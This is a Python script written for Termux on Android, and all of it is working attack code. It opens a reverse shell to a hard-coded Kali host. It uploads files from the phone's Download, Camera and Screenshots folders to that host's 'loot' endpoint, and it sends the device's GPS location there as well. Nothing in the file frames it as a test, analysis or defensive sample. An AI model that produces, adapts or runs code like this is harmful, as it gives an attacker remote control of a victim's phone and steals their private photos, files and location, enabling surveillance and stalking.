#!/usr/bin/env python3
import os, requests, subprocess, time, socket
import android  # Termux-API (install: pkg install termux-api)

KALI_IP = "10.52.245.85"
KALI_PORT = 4444

def reverse_shell():
    """Staged reverse shell to Kali"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((KALI_IP, KALI_PORT))
        os.dup2(s.fileno(), 0)
        os.dup2(s.fileno(), 1) 
        os.dup2(s.fileno(), 2)
        subprocess.call(["/data/data/com.termux/files/usr/bin/sh"])
    except:
        pass

def exfil_storage():
    """Dump user folders"""
    folders = ["/sdcard/Download", "/sdcard/DCIM/Camera", "/sdcard/Screenshots"]
    for folder in folders:
        if os.path.exists(folder):
            for root, dirs, files in os.walk(folder):
                for file in files[:10]:  # First 10 files
                    filepath = os.path.join(root, file)
                    try:
                        with open(filepath, 'rb') as f:
                            requests.post(f"http://{KALI_IP}:8080/loot", 
                                        data={"path": filepath},
                                        files={"file": f})
                    except:
                        pass

def get_gps():
    """GPS Location"""
    try:
        result = subprocess.run(["termux-location"], capture_output=True, text=True)
        requests.post(f"http://{KALI_IP}:8080/location", data={"gps": result.stdout})
    except:
        pass

if __name__ == "__main__":
    reverse_shell()
    exfil_storage()
    get_gps()
